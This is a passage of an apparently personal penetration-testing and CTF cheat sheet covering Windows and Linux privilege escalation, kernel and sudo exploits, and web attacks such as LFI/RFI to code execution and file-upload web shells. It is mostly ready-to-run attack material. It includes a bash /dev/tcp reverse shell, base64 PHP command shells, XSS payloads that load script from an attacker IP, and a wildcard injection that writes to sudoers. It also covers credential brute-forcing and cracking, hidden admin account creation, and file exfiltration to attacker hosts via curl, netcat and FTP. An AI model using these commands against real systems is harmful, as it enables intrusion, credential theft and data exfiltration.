# Check whether a found AutoRun executable is writable
.\accesschk.exe /accepteula -wuv "C:\Program Files\AutorunProgram\bin.exe"
copy C:\Users\Public\revy.exe "C:\Program Files\AutorunProgram\bin.exe"
shutdown /r /t 0  # Might work, but still debatable. The payload is actually triggerd by a login from the user for which the AutoRun executable is configured
```

## Writable service config
```powershell
sc.exe config $svc binpath= "C:\Users\Public\revy.exe"
net start $svc

# Alternative start/stop
sc.exe stop $svc
sc.exe start $svc
```

## Writable service binary path
```powershell
move "C:\Users\path\to\binary.exe" .\binary.exe.bak
cp revy.exe "C:\Users\path\to\binary.exe"
```

## Writable SMB/NFS share
```bash
# Upload a file that will get another user to authenticate to us with NTLM
python3 ntlm_theft.py -g lnk -s $local_ip -f revy  # Creates revy.lnk
sudo responder -I tun0  # Obtain netntlmv2 hash
john --format=netntlmv2 --wordlist=$ROCKYOU netntlmv2.txt

# Relay credentials to auth over SMB and dump SAM hashes or execute commands
impacket-ntlmrelayx -smb2support -t smb://$ip -debug
impacket-ntlmrelayx -smb2support -t smb://$ip -c whoami -debug
```

# Kernel exploits
## Linux
Dirty Cow (Kernel 2.6.22 < 3.9)
```bash
searchsploit -m linux/local/40847.cpp
g++ -Wall -pedantic -O2 -std=c++11 -pthread -o dcow 40847.cpp -lutil
./dcow -s
```

DirtyPipe (Kernel 5.8 < 5.16.11)
```bash
searchsploit -m linux/local/50808.c
gcc 50808.c -o dpipe
./dpipe
```
/etc/X11/xorg.conf.d/20-modesetting.conf
## Windows

# Software enum and exploits
## Sudo
sudo < v1.8.28
```bash
# CVE-2019-14287
sudo -l  # Needs to contain (ALL, !root) ALL
sudo -u#-1 /bin/bash
```

Sudo 1.8.31
```bash
# git clone https://github.com/Whiteh4tWolf/Sudo-1.8.31-Root-Exploit.git
sudoedit -s Y  # Not vulnerable if it prints usage instructions and exits
make
./exploit
```

Sudo 1.9.5p1
```bash
git clone https://github.com/worawit/CVE-2021-3156.git && cd CVE-2021-3156
python3 exploit_nss.py  # On target
```
## Jenkins
Enum/exploitation
```bash
curl -I $ip
searchsploit jenkins

# Go to http://$ip/script and get shell from there with Groovy commands

# Login brute-force with https://github.com/chryzsh/JenkinsPasswordSpray
Invoke-JenkinsPasswordSpray -URL http://$ip:8080 -UsernameFile .\users.txt -PasswordFile .\pws.txt -ContinueOnSuccesss $true -Force -Outfile .\sprayed-jenkins.txt
```

Interesting files
``` bash
# $JENKINS_HOME location options
/proc/self/environ  # Can list it as an environment variable
/var/lib/jenkins        # Most common on Debian/Ubuntu
/var/jenkins_home       # Common on Docker
/home/jenkins

# User files & creds
/var/jenkins_home/users/users.xml  # Contains actual usernames
/var/jenkins_home/users/$user/config.xml  # Contains user password hash
/var/jenkins_home/credentials.xml  # Can contain encrypted creds
/var/jenkins_home/secrets/initialAdminPassword
/var/jenkins_home/secrets/master.key
/var/jenkins_home/config.xml
println(hudson.util.Secret.decrypt("{XXX...}"))  # Decrypt creds in /script console
```

## WordPress
Enumeration
```bash
# Scan for vulnerable plugins or themes. See https://wpscan.com/plugins/
wpscan -e vp,vt --url http://$ip --api-token $WPSCAN_API_KEY
wpscan -e ap,at,cb,dbe --url http://$ip --api-token $WPSCAN_API_KEY
```

Web shell as admin
```bash
# Method 1: Edit the PHP code for the 404 page at `Appearance -> Theme Editor -> 404 Template` to include your reverse shell code -> access it at `/404.php&cmd=whoami`
curl 'http://$ip/404.php&cmd=whoami'
curl 'http://$ip/404.php&cmd=/bin/bash%20-c%20%27bash%20-i%20%3E%26%20/dev/tcp/127.0.0.1/443%200%3E%261%27'

# Method 2: Upload a custom plugin -> access shell at /wp-content/plugins/plugin-shell/revysimplest.php?cmd=whoami
zip -r plugin-shell.zip revysimplest.php
# Upload plugin
curl 'http://$ip/wp-content/plugins/plugin-shell/revysimplest.php?cmd=whoami'
```

## Keepass
```bash
# Attempt to crack the database's password
keepass2john Database.kdbx

# Dump all secrets
keepassxc-cli export -f csv Database.kdbx | column -s ',' -t
keepassdump Database.kdbx $kdbx_password

# Browse the databases. Could use Keepass GUI for this as well.
keepassxc-cli ls -R Database.kdbx
keepassxc-cli open Database.kdbx
keepassxc-cli show "$entry_path"
```

## doas
```bash
find / -perm -u=s -type f 2>/dev/null  # Finds doas
find / -name "doas.conf" -type f 2>/dev/null  # Looks for GTFOBins exploits for binaries mentioned here

# Syntax of doas.conf
permit nopass $user as root cmd $cmd args $args
```

## git
Enumeration on extracted Git repository
```bash
# Dump git repo from URL
git-dumper http://$ip/.git gitfiles # uv tool install git-dumper
gitleaks git gitfiles -r rep.json

# Find secrets
cat .git/config
git log
git log --all -p  # `git diff` for all commits

# Search for cresd
git log -S 'pass' --source --all  # Search through commits changing a string
git grep 'pass' $(git rev-list --all)  # Search through repo tree at every commit
```

## XAMPP
Find XAMPP version
```powershell
type C:/xampp/properties.ini
```

XAMPP 7.4.3 privilege escalation
```powershell
$file = "C:\xampp\xampp-control.ini"
$find = ((Get-Content $file)[2] -Split "=")[1]
$replace = "C:\Users\Public\revy.exe"
(Get-Content $file) -replace $find, $replace | Set-Content $file
```
# Static analysis
Find vulnerable dependencies in the current repo/dir based on their package manifests
```bash
trivy fs .
```

Scan code for vulnerabilities
```bash
opengrep scan -f ~/programs/opengrep_rules/php $dir
```
# Misc exploits

## Remote File Inclusion (RFI)
```bash
curl "http://$ip/?page=http://10.10.14.7/revysimplest.php&cmd=whoami"
```

## Local file inclusion (LFI)
Path traversal
```bash
# Look for files containing credentials, e.g., config files from the web server
# Play with the number of added "../" units to determine the web folder location 
wget http://$ip.com/get.php?file=../../../windows/system32/drivers/etc/hosts
wget http://$ip.com/get.php?file=../../../../../etc/passwd

# Windows web root: C:\inetpub\wwwroot or C:\wwwroot
# Linux web root: /var/www/html

# LFI targets
## (RFI if you haven't tried yet)
## PHP wrappers
## Log poisoning
## SSH Keys
## /etc/passwd usernames
## Software- or machine-specific files (web server credentials, config files, etc.)
```

PHP Wrappers for LFI to RCE
```bash
# data:// for command execution
?page=data://text/plain;base64,PD9waHAgZWNobyBzeXN0ZW0oJF9HRVRbImNtZCJdKTs/Pg==&cmd=whoami  # system($_GET['cmd'])
data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWyJjbWQiXSk7ID8%2BCg%3D%3D&cmd=whoami  # Same but with URL encoding

# php://filter chaining for RCE
# See https://github.com/synacktiv/php_filter_chain_generator
python3 php_filter_chain_generator.py --chain "<?php system(\$_GET['cmd']); ?>  "
filters=$(php_filter_chain_generator.py --chain "<?php system(\$_GET['cmd']); ?>  " | tail -n 1)
curl "http://$ip/?page=php://filter/$filters/resource=php://temp&cmd=whoami"

# php://filter for reading file contents. File path can be relative or absolute.
?page=php://filter/read=convert.base64-encode/resource=/var/www/html/config.php
?page=php://filter/read=convert.base64-encode/resource=config.php

# zip:// for RCE if you can upload it. Also works for phar://
echo "<?php system(\$_GET['cmd']); ?>" > payload.php
zip payload.zip payload.php  # Upload payload.zip
curl "http://$ip/?page=zip://payload.zip%23payload.php&cmd=whoami"

# expect:// for RCE
expect://whoami
```

Log poisoning for LFI to RCE
```bash
curl http://$ip/ --user-agent "<?php echo system(\$_GET['cmd']); ?>"
curl 'http://target.com/index.php?page=../../../../var/log/apache2/access.log&cmd=whoami'  # Or other access log file for the web server running on the target
```

## File upload for web shell
- File upload extension bypasses
	- Mime-type magic byte prepending
	- extension deforming (pHp)
	- extension chaining (.php.odt, .php%00.odt)

Prepend magic bytes of another file type to bypass mime-type checks
```bash
echo -n '%PDF-' > revy.php && cat ~/shells/revysimple.php >> revy.php
echo -n '0x89504E470D0A1A0A' | xxd -r > revy.php && cat ~/shells/revysimple.php >> revy.php
```

File extension filter bypasses
```bash
# Double extension
.png.php


# Change MIME type
Content-Type: image/jpeg
Content-Type: image/png

# .htaccess upload to define another extension for PHP files
AddType application/x-httpd-php .jpg
echo "AddType application/x-httpd-php .png" > .htaccess
mv revy.php revy.png

# PHP extensions to try
.php
.pHp
.PhP
.php%00.jpg
.php\x00.jpg
.phtml
.php3
.php4
.php5
.phar
.phps
.php.inc

# ASP extensions
.asp
.aspx
.cer
.asa

# Double extension (Apache 2.4.29 and potentially others)
.php.png
.php.jpg
```

## Command injection
### Bash command injection
Characters for command chaining
```bash
# Direct chaining
;
\n  # %0A in URL encoding
&
# Chaining depending on the first command's success/failure
&&
||

# Use files as output or input for the command
> file.txt
< file.txt
```

Characters that aid you in actually executing the command
```bash
\t  # %09 in URL encoding
${IFS}
' '  # Whitespace

# Less certain or only applicable in certain contexts
\n
```

Bash argument injection for variable `$vulny`
```bash
# Vulnerable code: `ls $vuln`  # Note that there are no quotation marks
## Inject a parameter of your choosing
vuln='somefile.txt'
## Inject options
vuln='-lah'
## Inject wildcard for file expansion so you can inject files or options
touch -- '-lah'
vuln='*'
```

### Windows command injection
Command string to determine whether the environment is `cmd.exe` or `powershell`
```
(dir 2>&1 *`|echo CMD);&<# rem #>echo PowerShell
```
## Cross-Site Scripting (XSS)
```bash
# Special characters to test for: < > ' " { };

# Payloads
<script src="http://10.10.14.7/evil.js"></script>
<img src="http://10.10.14.7/bro">
<img src=x onerror="location.href='http://10.10.14.7/bro'">
<iframe src="http://10.10.14.7/bro"></iframe>

# evil.js examples executed by victim
## CSRF: send a request on behalf of the user
fetch("https://target.com/bro", {
	method: "POST",
    headers: {
      "Content-Type": "application/x-www-form-urlencoded"  # Or "application/json"
    },
    body: "key=value"  # Or `JSON.stringify({ key: "value" })`
});
## Sending requests with xmlhttprequest
xmlhttp = new XMLHttpRequest();
xmlhttp.open("GET", url, false);  # url can be "/relative/path" or full URL

# LFI
<img src=x onerror="document.write('<iframe src=file:///etc/passwd></iframe>')"/>
<script>document.write('<iframe src=file:///etc/passwd></iframe>');</script>

# Bypasses
<script>eval(String.fromCharCode(65,65,65,65))</script>

# Resources for more payloads
/usr/share/seclists/Fuzzing/XSS/  # Basic payloads and bypasses
https://github.com/terjanq/Tiny-XSS-Payloads
```

## Credential brute-forcing
```bash
nxc smb $ip -u users.txt -p passwords.txt  # SMB, AD
nxc smb $ip -u users.txt -p passwords.txt  # SMB, local
nxc rdp $ip -u users.txt -p passwords.txt  # RDP, AD
nxc ldap $ip -u users.txt -p passwords.txt  # LDAP, AD
hydra -L users.txt -P passwords.txt ssh://$ip  # SSH
hydra -L users.txt -P passwords.txt -s ssh://$ip  # SSH with username as password
```

## Password cracking
Hashcat
```bash
hashcat --username ... # Required if you want to keep the part before the colon

hashcat -d 1 -a 0 -m $m hashes.txt ./rockyou.txt  # Use device 1 for GPU on Windows

hashcat -d 1 -a 0 -m 1000 asrep_hash.txt $wl # NTLM
hashcat -d 1 -a 0 -m 18200 asrep_hash.txt $wl # AS-REP roasting
hashcat -d 1 -a 0 -m 13100 tgsrep_hash.txt $wl  # Kerberoasting service ticket

hashcat -d 1 -a 0 -m 500  # Simple bcrypt
hashcat -d 1 -a 0 -m 1800 # Unshadowed hashes starting with $6$ (SHA512crypt)

hashcat -d 1 -a 0 -m 2100 # DCC2/MSCache2, for cached creds from secretsdump
```

John the Ripper
```bash
john --format=NT --wordlist=$ROCKYOU hashes.txt
john --format=crypt --wordlist=$ROCKYOU unshadowed  # for $y$, which is yescrypt
```

Default credentials
```bash
admin:admin
admin:password
root:root
root:toor
root:password
```

Custom wordlist generation
```bash
crunch 11 11 -t 'CoolWord%%!'  # CoolWord01!, CoolWord02!, etc.
crunch 11 11 -t 'CoolWord77^'  # CoolWord77!, CoolWord02@, etc.

# Hashcat hash mode
hashcat -a 3 -m $hashtype hashes.txt 'aaa?d?d!'
```

Find hash type
```bash
hashid 'hash_string'
```

## Container escapes
Enum

```bash
cat /proc/1/mounts  # Find `device / fs_type ...` -> then `mount device /mnt/host`
find / -name "*docker*"
uname -a  # Look for kernel exploits since containers share the hosts' kernel
cat /etc/hosts
cat /proc/*/environ

# Docker command reference
ps auxww | grep -i docker  # Look for container IDs or names, or guess a name
sudo docker exec -it --user root --privileged $containerIdOrName /bin/bash  # Shell as root

# Mount 
mount  # Show devices before going into a container
sudo docker exec -it --user root --privileged $containerIdOrName /bin/bash
mkdir fs
mount /dev/sda
```

## Mountable drives/images
```bash
sudo mount -o loop disk.img ./mnt_disk
sudo mount -t nfs $ip:/path/from/showmount ./mnt_nfs
```

## Add new administrator account on Windows
```powershell
net user duncan duncanisgoed /add
net localgroup Administrators duncan /add
net user; net localgroup Administrators  # verify
```

## Read a read-protected file as Administrator or SYSTEM
Run this if you get `Access to the path ... is denied` for a file despite being local admin
```powershell
takeown /F $file /A
icacls $file /grant "Administrator:(R)" /inheritance:r
cat $file
```

## Analyzing and exploiting custom binaries
Linux ELF analysis
```bash
ghidra  # Decompile the binary for more info
ltrace $custombin  # Finds calls outside of the binary -> if a call doesn't use an absolute path, you can overwrite it with a locally crafted binary in a dir in PATH
strings $custombin  # Look for lirbary imports, function calls, creds, etc.
```

## Wildcard injection
tar: inject command line options using files in the target directory
```bash
# Vulnerable command: `cd /opt/dir && tar -zxf /opt/backup.tar.gz *`
cd /opt/dir; echo "/tmp/revy" >> revy.sh; chmod +x revy.sh
echo a > '--checkpoint=1'
echo b > '--checkpoint-action=exec=sh revy.sh'  # revy.sh executes /tmp/revy
# The command will now execute `tar -zxf /opt/backup.tar.gz --checkpoint=1 '--checkpoint-action=exec=sh revy.sh' revy.sh`
```

zip wildcard injection
```bash
# Vulnerable command: `cd /opt/dir && 7za a backup.zip -tzip *.zip > backup.log`
cd /opt/dir
ln -s /root/.ssh/id_rsa revy.txt
ln -s /root/.bash_history revy2.txt
touch @revy.txt @revy2.txt # Tells 7z to read the contents of revy.txt and revy2.txt as a file list -> contents will be printed to stderr, so in this case to the backup log
cat /opt/dir/backup.log
```

chown/chmod wildcard injection
```bash
# Vulnerable command: `chown root *` or `chmod *`
touch refy  # File with ourselves as owner
touch -- --reference=refy  # Injects `--reference=refy` for the `chown` command, which will cause us to be the owner of any files targeted by chown
touch revylink
ln -s /etc/passwd revylink
```

rsync wildcard injection
```bash
# Vulnerable command: `chown rsync *`
echo 'echo "MYUSERNAMEHERE ALL=(root) NOPASSWD: ALL" >> /etc/sudoers' > revy.sh
touch -- "-e sh revy.sh"
```
## Client-side attacks
### OpenOffice macro generation
```bash
# git clone https://github.com/0bfxgh0st/MMG-LO.git
python3 mmg-odt.py windows 192.168.45.224 443
```

### Malicious PDF generation
```bash
# git clone https://github.com/superzerosec/evilpdf
# uv venv; uv pip install pypdf2
python3 evilpdf.py
```

# File transfer
## Uploads
HTTP
```bash
# Using `wget` in bash and PowerShell
python3 -m http.server 80 --bind 10.10.10.7  # On attacker
wget http://10.10.10.7/revy.elf -O ./revy.elf  # On target

# In cmd.exe on Windows
certutil -urlcache -split -f http://10.10.10.7/revy.exe revy.exe

# Windows dirs to upload to
C:\Users\Public
C:\Windows\Temp
C:\Temp
```

SMB
```powershell
copy \\192.168.45.223\smb\up\revy.exe C:\Users\Public\revy.exe
```

FTP
```powershell
uv run python -m pyftpdlib -w
$dst = "ftp://192.168.45.223:2121/PowerUp.ps1"
(New-Object Net.WebClient).DownloadFile("$dst","C:\Users\Public\powerup.ps1")
```
## Downloads
SMB
```bash
impacket-smbserver -smb2support smb /home/kali/smbhome  # On kali
copy $file_name \\10.10.14.1\smb
robocopy /E /R:0 . \\10.10.14.1\smb\$directory
```

HTTP
```bash
# Attacker
uv venv
uv pip install uploadserver
uv run uploadserver 80

# Target
curl.exe -F 'files=@mimi_output.txt' http://192.168.49.129/upload
# pwsh
curl -Uri "http://192.168.45.223:80/upload" -Method Post -InFile "C:\Users\Public\Documents\20250909061040_bloodhound.zip" -ContentType "multipart/form-data"
# pwsh option 2
$server = "10.10.14.48";
$u="http://$server/upload";$f="C:\Users\s.smith\Desktop\WinDirStat.lnk";$b=[guid]::NewGuid().ToString();$lf="`r`n";$fn=[IO.Path]::GetFileName($f);$fb=[IO.File]::ReadAllBytes($f);$pre="--$b$lf"+"Content-Disposition: form-data; name=`"files`"; filename=`"$fn`"$lf"+"Content-Type: application/octet-stream$lf$lf";$post="$lf--$b--$lf";$bd=([Text.Encoding]::UTF8.GetBytes($pre))+$fb+([Text.Encoding]::UTF8.GetBytes($post));$wc=New-Object Net.WebClient;$wc.Headers["Content-Type"]="multipart/form-data; boundary=$b";[Text.Encoding]::UTF8.GetString($wc.UploadData($u,"POST",$bd))

```

FTP
```powershell
# Attacker
uv venv
uv pip install pyftpdlib
uv run python -m pyftpdlib -w

# Target
$file = "mimi_output.txt"
$src = "C:/users/public/$file"
$dst = "ftp://192.168.45.228:2121/$file"
(New-Object Net.WebClient).UploadFile("$dst","$src")
```

Netcat
```bash
nc -lvnp 80 > file.txt  # On attacker, where file.txt doesn't exist yet
nc 10.10.10.7 80 < file.txt  # On target, where the interesting file is located
```

## File type conversion
Base64 conversion on Windows
```powershell
# Base64 to binary (.exe) in PowerShell
[System.IO.File]::WriteAllBytes(
    "C:\users\offsec\winpeas.exe",
    [System.Convert]::FromBase64String((Get-Content -Raw "C:\Users\offsec\winpeas.b64"))
)

# Base64 to text
[System.Text.Encoding]::UTF8.GetString(
    [System.Convert]::FromBase64String((Get-Content -Raw "shell.b64"))
)

# In cmd.exe
certutil -decode C:\Users\Public\whoami.b64 C:\Users\Public\whoami.exe
```

# Exploit compilation
Cross-compilation
```bash
# Cross-compiling for Windows from Linux
x86_64-w64-mingw32-gcc adduser.c -o adduser.exe  # Windows x64
x86_64-w64-mingw32-gcc ~/scripts/source/adduser_windows.cpp --shared -o beyondhelper.dll  # Windowss x64 DLL  # Requires `apt install g++-mingw-w64-x86-64`
i686-w64-mingw32-gcc exploit.c -o exploit  # i686

# Cross-compilation using a Docker container (example for Ubuntu 20.04)
docker run --rm -it -v "$PWD:/src" ubuntu:20.04 /bin/bash  # apt install gcc make

# Zig: compile static binary
zig targets  # View target archs. Will probably be "x86_64-linux-musl" or "*-gnu"
zig cc -target $target exploit.c -o exploit -oS
ldd exploit # Verify that there are no dependencies

# Compile shared object (.so)
gcc -fPIC -shared -o revy.so revy.c
zig cc -target x86_64-linux-musl -fPIC -shared revy.c -o revy.so  # Cross-compile

# Find glibc version on system
ldd --version
```

Python2 environment setup
```bash
python3 -m venv venv
venv/bin/pip3 install virtualenv==20.21.1
venv/bin/virtualenv -p /usr/bin/python2 py2env`
```

Python2 docker container setup
```bash
# TODO
```

# Tunneling
SSH
```bash
# Local/remote port forwarding
ssh -f -N -L $lport:$remote_ip:$rport $user@$pivot_ip  # lport on local machine leads to rport on remote IP as seen from pivot IP
ssh -f -N -R 0.0.0.0:$rport:127.0.0.1:$lport $user@$pivot_ip  # lport publicly accessible at rport on the remote host -> useful for chaining reverse shells?
ssh -f -N -R 0.0.0.0:$rport:$pivot_ip:$rport2 $user@$pivot_ip  # Like local port forwarding but on the pivot IP

# Dynamic port forwarding
ssh -D 1080 $user@$ip  # SOCKS5 proxy at localhost:1080
proxychains nc 127.0.0.1 22  # Run commands prepended with `proxychains`
```

Chisel
```bash
# Forward attacker:lport to remote_ip:rport
chisel server -p 8000 --reverse  # On attacker
.\chisel.exe client $local_ip:8000 R:$lport:$remote_ip:$rport # On target

# Dynamic port forwarding
.\chisel.exe client $local_ip:8000 R:socks # On target

# Local port forwarding example
chisel client 192.168.45.223:8000 R:13306:127.0.0.1:3306
```

Ligolo-ng
```bash
# Set up tun (tunnel) interface on the attacker, i.e., on the proxy server
sudo ip tuntap add user kali mode tun ligolo
sudo ip link set ligolo up

# Tunnel (proxy == attacker, agent == target)
./proxy -laddr 0.0.0.0:8000 -selfcert  # Or ligolo_proxy
.\agent.exe -connect 192.168.45.223:8000 -ignore-cert

# Start tunnel functionality
session  # Press enter on the right session
ifconfig  # Find subnets
# Add route to subnet
sudo ip route add $subnet dev ligolo  # E.g., subnet == 172.16.109.0/24
ip route list
# Start tunnel
start
listener_add --socks5 127.0.0.1:1080  # SOCKS5 proxy

# Cleanup
sudo ip route flush dev ligolo

# Local port forwarding for all of the agent's local ports
sudo ip route add 240.0.0.1/32 dev ligolo
nc 240.0.0.1 $port

# Start a second tunnel for double pivoting
sudo ip route add $subnet dev ligolo2
start --tun ligolo2

# Misc
## Use `nmap --unprivileged` to make it work if it's failing
## Obtain binaries here: https://github.com/nicocha30/ligolo-ng/releases
## Use `StartProcess -NoNewWindow` to start the agent in the background so you can retain the shell  # `Start-Process -NoNewWindow .\ligolo_agent.exe -argumentlist '-connect 192.168.45.223:8000 -ignore-cert'`
```

# Finding exploits
Search for and download exploits
```bash
# searchsploit - search through ExploitDB
## alias sspl='searchsploit --exclude=dos'
searchsploit softwarename
searchsploit -m linux/local/40847.cpp  # Copy to current dir ("mirror")
searchsploit -x linux/local/40847.cpp  # Examine

# getsploit - search through Exploit-DB, Metasploit, Packetstorm, and more.
## Setup
getsploit --set-key $VULNERS_API_KEY
getsploit --update
getsploit softwarename code execution
getsploit -l softwarename  # Search locally instead of using online APIs
```

Use DuckDuckGo from the terminal to find exploit info
```bash
ddgr softwarename exploit site:github.com
```
# Metasploit
Reverse shell handler usage
```bash
msfconsole -q
use multi/handler
SET LHOST $local_ip
SET LPORT $port
set payload windows/meterpreter/reverse_tcp  # or standard shell_reverse_tcp
run

# One-line startup
msfconsole -x "use multi/handler; set RHOSTS $ip; set LPORT=$local_ip set LPORT 443; set payload windows/meterpreter/reverse_tcp"

# When payload is triggered
shell
```

# Port scanning
```bash
nmap -T4 -sS -p- -sC -sV $ip  # Nmap SYN, all ports, default scripts, version scan
nc -zvn $ip 1-1000  # Slow, so go with 1-1000 or 1-5000 before doing 1-65535
rustscan -a $ip -r 1-65535

# Over proxychains
sudo proxychains -q nmap -sT -Pn -n --top 50 $ip

# Powershell
Test-NetConnection -Port $port $ip
1..1000 | % {echo ((New-Object Net.Sockets.TcpClient).Connect("$ip", $_)) "TCP port $_ is open"} 2>$null  # Slow

# Host discovery
nmap -sn 10.10.10.0/24
```

# Data dump
Web application root directories
```bash
# Windows
C:\inetpub\wwwroot
C:\xampp\htdocs
C:\wamp64\www
C:\wampp\www
C:\wamp\www

# Linux
/var/www/html
/usr/share/nginx/html
```

PHP system call functions
```php
system()
exec()
shell_exec()
passthru()
`whoami` // backticks
```

Default creds
```bash
phpMyAdmin - root:
```

# Misc command cheat sheet

## Directory brute-forcing

```bash
# feroxbuster
feroxbuster --output ferox.out --depth 2 --filter-status 404 --wordlist /usr/share/seclists/Discovery/Web-Content/raft-medium-words.txt --url
feroxbuster --silent  # URLs only
```

## VM image analysis

```bash
# Extract an OVA file containing the ISO and VMDK files
tar xvf vm.ova
# Obtain a file directly from the VMDK image
virt-cat -a vm.vmdk /etc/passwd > passwd
# Extract the entire filesystem from the VMDK image
mkdir fs
virt-copy-out -a vm_name.vmdk  / fs
```

## Disk image mounting

```bash
file disk.dd  # Says the file is a Linux ext4 filesystem
fdisk -l disk.img  # Check partitions

mkdir mnt
# Mount full image or disk partition at given offsect
sudo mount disk.dd ./mnt
sudo mount -o ro,loop,offset=$((START_SECTOR*512)) disk.img /mnt/ext4
```

## Wireshark/tshark PCAP analysis

```bash
# Extract the data payload as hex
tshark -r cap.pcap -T fields -e data
tshark -r cap.pcap -T fields -e icmp.data
tshark -r cap.pcap -T fields -e tcp.payload

# Filter out boring TCP content
tshark -r cap.pcap -Y '!(tcp && tcp.len == 0)'

# Disable decoding heuristics for a given protocol to extract data for other protos
tshark -r cap.pcap -T fields -e data --disable-heuristic $protocol

# Filter for certain network protocols and content
tshark -r cap.pcap -Y 'http.request.method == "GET"'
tshark -r cap.pcap -Y "tcp.port == 27017 and tcp.len > 0"
```

## Disk image investigation

```bash
# Find .service files indicating services/daemons that run on startup
fd . -e service etc/systemd/system/
ls etc/init.d

# Crontabs
ls etc/cron*
ls var/spool/cron/crontabs  # Vindt de crontab van de root user

# Logs
ls var/log/*

# Check application-specific log files
## Nginx
ls etc/nginx/sites-available  # Vindt athletes.cyberlympics.summerschool.sh
cat etc/nginx/sites-available/athletes.cyberlympics.summerschool.sh

# Check journalctl logs for SSH auth attempts from IPs
journalctl --directory=var/log/journal/ --utc
```

## Reverse engineering

```bash
# Start Ghidra MCP
uv run bridge_mcp_ghidra.py --transport sse --mcp-host 127.0.0.1 --mcp-port 8081 --ghidra-server http://127.0.0.1:11600/
```

## Encryption/decryption

```bash
# Decrypt with AES-128-CBC
xxd -r -p ciphertext.hex | openssl enc -d -aes-128-cbc -K $32byte_key -iv 00000000000000000000000000000000 -nopad

# Decrypt with XOR -> uv tool install xortool
xortool-xor -n -f ciphertext.bin -h $keyHex

# Decrypt ROT-13
tr 'A-Za-z' 'N-ZA-Mn-za-m' < encrypted.txt

# RSA
## Public (p + q)
p=$(BC_LINE_LENGTH=0 bc <<< "($s+sqrt($s*$s-4*$n))/2")
RsaCtfTool -n "$n" -p "$p" -e "$e" --decrypt "$c"
## Small e with different n multiple times
### Set n1,n2,n3 and their corresponding integer ciphertexts c1,c2,c3.
rsaDir=$(mktemp -d)
RsaCtfTool --createpub -n "$n1" -e 3 > "$rsaDir/key1.pem"
RsaCtfTool --createpub -n "$n2" -e 3 > "$rsaDir/key2.pem"
RsaCtfTool --createpub -n "$n3" -e 3 > "$rsaDir/key3.pem"
RsaCtfTool --publickey "$rsaDir/key*.pem" --attack hastads --decrypt "$c1,$c2,$c3"
## Small private exponent d.
RsaCtfTool --publickey "$publicKeyFile" --attack wiener --decrypt "$c"

```

# Encoding/decoding

```bash
# Decode arbitrarily encoded strings -> cargo install ciphey
ciphey -t $encoded -r $knownPlaintext -d
```

## Running ARM binaries

```bash
# Obtain ARM64 glibc package and extract it
wget -O libc6_arm64.deb http://http.kali.org/kali/pool/main/g/glibc/libc6_2.42-13_arm64.deb
mkdir -p arm64-root                             
dpkg-deb -x libc6_arm64.deb arm64-root

# Run the binary
qemu-aarch64 -cpu max -L arm64-root/usr ./binary
```

# OCR

```bash
# sudo apt install tesseract-ocr tesseract-ocr-eng
tesseract img.png stdout --psm 6
```

# File carving

```bash
# Hidden streams or images in video file
ffprobe -v error -show_streams -show_format "$videoFile"
# Set streamIndex from ffprobe; do not assume the default video/audio stream.
ffmpeg -v error -i "$videoFile" -map "0:$streamIndex" -frames:v 1 "$attachedPng"
ffmpeg -v error -i "$videoFile" -map "0:$streamIndex" -c copy "$extraAudioFile"

# Java reversing
javap -c -p "$javaClass" > "$bytecodeTxt"
jar tf "$javaJar"
javap -c -p -classpath "$javaJar" "$fullyQualifiedClass" > "$bytecodeTxt"
grep -nE 'String |charAt|equals|reverse|Base64|xor|ixor|apply|brew|validate' "$bytecodeTxt"
```

## Pwn - Angr stack overflow detection

```python
#!/usr/bin/env python3
"""Solve an easy stack smashing CTF challenge with angr and write the payload.

The payload is written to ./angr_payload.bin relative to the *current
working directory* from which this script is run.
"""
import sys
from pathlib import Path

import angr

BINARY="pancakes"

try:
    import claripy
except ModuleNotFoundError:  # some angr 10 wheels bundle claripy under angr
    claripy = angr.claripy

# This script lives in tudctf-2025-challenges/pwn/stacking-pancakes/
CHAL_DIR = Path(__file__).resolve().parent / "files"
BIN = CHAL_DIR / BINARY

# 64-byte buf + 5 * 16-byte ingredient buffers + 8 bytes padding
# + 4-byte ingredient3_count + 4-byte ingredient4_count.
INPUT_LEN = 160


class SymbolicScanf(angr.SimProcedure):
    """Model scanf("%s", buf) as a fixed-size symbolic input write."""

    def run(self, fmt, dest):
        chars = [claripy.BVS(f"c{i}", 8) for i in range(INPUT_LEN)]

        for i, c in enumerate(chars):
            self.state.memory.store(dest + i, c)
            # scanf("%s") stops at whitespace, so the real payload cannot
            # contain any of these bytes.
            self.state.add_constraints(
                c != 0x09,  # tab
                c != 0x0a,  # newline
                c != 0x0b,  # vertical tab
                c != 0x0d,  # carriage return
                c != 0x20,  # space
            )

        # Real scanf writes a NUL after the token.
        self.state.memory.store(dest + INPUT_LEN, claripy.BVV(0, 8))
        self.state.globals["chars"] = chars
        return 1


def main():
    proj = angr.Project(str(BIN), auto_load_libs=False)
    proj.hook_symbol("__isoc99_scanf", SymbolicScanf())

    simgr = proj.factory.simulation_manager(proj.factory.entry_state())

    # system@plt is reached only when all of the ingredient checks pass.
    target = proj.loader.main_object.plt["system"]
    print(f"[*] exploring for system@plt = {target:#x}")
    simgr.explore(find=target)

    if not simgr.found:
        print("[-] no path found")
        return 1

    found = simgr.found[0]
    payload = bytes(found.solver.eval(c) for c in found.globals["chars"])

    print(f"[+] payload ({len(payload)} bytes):")
    print(repr(payload))

    out_path = Path.cwd() / "angr_payload.bin"
    out_path.write_bytes(payload)

    print(f"[+] wrote {len(payload)} bytes to {out_path}")
    print(f"[*] run it with: (cd {CHAL_DIR} && ./{BINARY} < {out_path})")
    return 0


if __name__ == "__main__":
    sys.exit(main())
```
